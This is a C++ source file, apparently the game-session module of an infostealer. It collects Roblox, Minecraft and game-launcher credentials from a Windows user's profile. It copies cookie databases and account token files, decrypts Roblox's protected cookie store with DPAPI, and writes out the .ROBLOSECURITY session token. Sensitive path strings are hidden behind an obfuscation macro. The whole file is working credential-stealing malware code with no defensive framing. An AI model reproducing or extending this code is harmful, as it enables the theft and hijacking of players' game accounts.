#include "game_sessions.h"
#include "crypto.h"
#include "file_utils.h"

#include <set>
#include <string>
#include <vector>

namespace {

std::string json_string(const std::string& json, const std::string& key) {
    const std::string marker = "\"" + key + "\"";
    size_t position = json.find(marker);
    if (position == std::string::npos) return {};
    position = json.find(':', position + marker.size());
    if (position == std::string::npos) return {};
    position = json.find('"', position + 1);
    if (position == std::string::npos) return {};
    const size_t end = json.find('"', position + 1);
    if (end == std::string::npos) return {};
    return json.substr(position + 1, end - position - 1);
}

size_t grab_roblox(const std::wstring& out_dir) {
    const std::wstring local = get_known_folder(CSIDL_LOCAL_APPDATA);
    const std::wstring source = join_path(local, L"Roblox");
    if (!directory_exists(source)) return 0;

    const std::wstring destination = join_path(out_dir, L"games\\Roblox");
    ensure_directory(destination);
    size_t copied = 0;

    const std::vector<std::wstring> relative_files = {
        XOBFW(L"LocalStorage\\RobloxCookies.dat"),
        L"LocalStorage\\appStorage.json",
        L"GlobalBasicSettings_13.xml",
        L"AnalyticsSettings.xml",
        L"frm.cfg"
    };
    for (const auto& relative : relative_files) {
        if (copy_file_if_exists(join_path(source, relative),
                                join_path(destination, relative))) {
            ++copied;
        }
    }

    std::vector<std::wstring> webview_roots = {
        join_path(source, L"UniversalApp\\WebView2\\EBWebView")
    };
    const std::wstring versions = join_path(source, L"Versions");
    WIN32_FIND_DATAW version_data = {};
    HANDLE version_find = FindFirstFileW(join_path(versions, L"*").c_str(),
                                         &version_data);
    if (version_find != INVALID_HANDLE_VALUE) {
        do {
            if (!(version_data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ||
                wcscmp(version_data.cFileName, L".") == 0 ||
                wcscmp(version_data.cFileName, L"..") == 0) {
                continue;
            }
            const std::wstring candidate = join_path(
                join_path(versions, version_data.cFileName),
                L"RobloxPlayerBeta.exe.WebView2\\EBWebView");
            if (directory_exists(candidate)) {
                webview_roots.push_back(candidate);
            }
        } while (FindNextFileW(version_find, &version_data));
        FindClose(version_find);
    }

    for (size_t i = 0; i < webview_roots.size(); ++i) {
        const std::wstring root = webview_roots[i];
        const std::wstring target = join_path(
            join_path(destination, L"WebView2"),
            std::to_wstring(i));
        if (copy_file_if_exists(join_path(root, XOBFW(L"Local State")),
                                join_path(target, XOBFW(L"Local State")))) {
            ++copied;
        }
        const std::vector<std::wstring> network_files = {
            XOBFW(L"Cookies"), XOBFW(L"Cookies-journal"), L"Device Bound Sessions",
            L"Device Bound Sessions-journal"
        };
        for (const auto& file : network_files) {
            if (copy_file_if_exists(
                    join_path(join_path(root, L"Default"), XOBFW(L"Network\\")+ file),
                    join_path(target, XOBFW(L"Network\\")+ file))) {
                ++copied;
            }
        }
    }

    std::vector<BYTE> app_bytes;
    if (read_all_bytes(join_path(destination, L"LocalStorage\\appStorage.json"),
                       app_bytes)) {
        const std::string app(app_bytes.begin(), app_bytes.end());
        std::string account;
        const char* fields[] = {"Username", "DisplayName", "UserId"};
        for (const char* field : fields) {
            const std::string value = json_string(app, field);
            if (!value.empty()) account += std::string(field) + "=" + value + "\r\n";
        }
        if (!account.empty()) {
            write_utf8_file(join_path(destination, L"account.txt"), account);
        }
    }

    std::vector<BYTE> cookie_bytes;
    if (read_all_bytes(
            join_path(destination, XOBFW(L"LocalStorage\\RobloxCookies.dat")),
            cookie_bytes)) {
        const std::string wrapper(cookie_bytes.begin(), cookie_bytes.end());
        const std::string encoded = json_string(wrapper, XOBF("CookiesData"));
        const std::vector<BYTE> protected_data = b64_decode(encoded);
        std::vector<BYTE> plain;
        if (!protected_data.empty() && dpapi_decrypt(protected_data, plain)) {
            const std::string cookies(plain.begin(), plain.end());
            write_utf8_file(
                join_path(destination, XOBFW(L"cookies_decrypted.txt")), cookies);

            const std::string marker = XOBF(".ROBLOSECURITY\t");
            const size_t token_start = cookies.find(marker);
            if (token_start != std::string::npos) {
                const size_t value_start = token_start + marker.size();
                size_t value_end = cookies.find(';', value_start);
                if (value_end == std::string::npos) {
                    value_end = cookies.find_first_of("\r\n", value_start);
                }
                if (value_end == std::string::npos) {
                    value_end = cookies.size();
                }
                const std::string token =
                    cookies.substr(value_start, value_end - value_start);
                if (!token.empty()) {
                    write_utf8_file(
                        join_path(destination, XOBFW(L"roblosecurity.txt")),
                        token + "\r\n");
                }
            }
            copied += 2;
        }
    }

    return copied;
}

size_t grab_minecraft(const std::wstring& out_dir) {
    const std::wstring roaming = get_known_folder(CSIDL_APPDATA);
    const std::wstring local = get_known_folder(CSIDL_LOCAL_APPDATA);
    const std::wstring destination = join_path(out_dir, L"games\\Minecraft");
    ensure_directory(destination);
    size_t copied = 0;

    struct Source {
        std::wstring path;
        std::wstring label;
    };
    const std::vector<Source> sources = {
        {join_path(roaming, L".minecraft\\launcher_accounts.json"),
         L"launcher_accounts.json"},
        {join_path(roaming, L".minecraft\\launcher_accounts_microsoft_store.json"),
         L"launcher_accounts_microsoft_store.json"},
        {join_path(roaming, L".minecraft\\launcher_profiles.json"),
         L"launcher_profiles.json"},
        {join_path(roaming, L".minecraft\\usercache.json"), L"usercache.json"},
        {join_path(roaming, L".minecraft\\options.txt"), L"options.txt"},
        {join_path(roaming, L".minecraft\\servers.dat"), L"servers.dat"},
        {join_path(roaming, L"PrismLauncher\\accounts.json"),
         L"PrismLauncher_accounts.json"},
        {join_path(roaming, L"MultiMC\\accounts.json"),
         L"MultiMC_accounts.json"},
        {join_path(roaming, L"ModrinthApp\\app.db"),
         L"ModrinthApp_app.db"},
        {join_path(local,
                   L"Packages\\Microsoft.MinecraftUWP_8wekyb3d8bbwe\\LocalState"),
         L"Bedrock_LocalState"}
    };

    for (const auto& item : sources) {
        const DWORD attributes = GetFileAttributesW(item.path.c_str());
        if (attributes == INVALID_FILE_ATTRIBUTES) continue;
        const std::wstring target = join_path(destination, item.label);
        if (attributes & FILE_ATTRIBUTE_DIRECTORY) {
            if (item.label == L"Bedrock_LocalState") {
                const std::vector<std::wstring> selected = {
                    L"games\\com.mojang\\minecraftpe\\options.txt",
                    L"games\\com.mojang\\minecraftpe\\clientsettings.json",
                    L"games\\com.mojang\\minecraftpe\\settings.dat"
                };
                for (const auto& relative : selected) {
                    if (copy_file_if_exists(join_path(item.path, relative),
                                            join_path(target, relative))) {
                        ++copied;
                    }
                }
            }
        } else if (copy_file_if_exists(item.path, target)) {
            ++copied;
        }
    }

    return copied;
}

size_t grab_launcher_configs(const std::wstring& out_dir) {
    const std::wstring local = get_known_folder(CSIDL_LOCAL_APPDATA);
    const std::wstring roaming = get_known_folder(CSIDL_APPDATA);
    const std::wstring destination = join_path(out_dir, L"games\\launchers");
    size_t copied = 0;

    struct Source {
        std::wstring path;
        std::wstring label;
    };
    const std::vector<Source> sources = {
        {join_path(local, L"EpicGamesLauncher\\Saved\\Config\\Windows"),
         L"Epic\\Config"},
        {join_path(local, L"Riot Games\\Riot Client\\Config"),
         L"Riot\\Config"},
        {join_path(local, L"Ubisoft Game Launcher"),
         L"UbisoftConnect"},
        {join_path(local, L"Electronic Arts\\EA Desktop"),
         L"EA_Desktop"},
        {join_path(roaming, L"Battle.net"),
         L"Battle.net"}
    };

    for (const auto& item : sources) {
        const DWORD attributes = GetFileAttributesW(item.path.c_str());
        if (attributes == INVALID_FILE_ATTRIBUTES) continue;
        const std::wstring target = join_path(destination, item.label);
        if (attributes & FILE_ATTRIBUTE_DIRECTORY) {
            copied += copy_directory(item.path, target);
        } else if (copy_file_if_exists(item.path, target)) {
            ++copied;
        }
    }
    return copied;
}

}  // namespace

size_t grab_game_sessions(const std::wstring& out_dir) {
    ensure_directory(join_path(out_dir, L"games"));
    size_t copied = 0;
    copied += grab_roblox(out_dir);
    copied += grab_minecraft(out_dir);
    copied += grab_launcher_configs(out_dir);
    return copied;
}
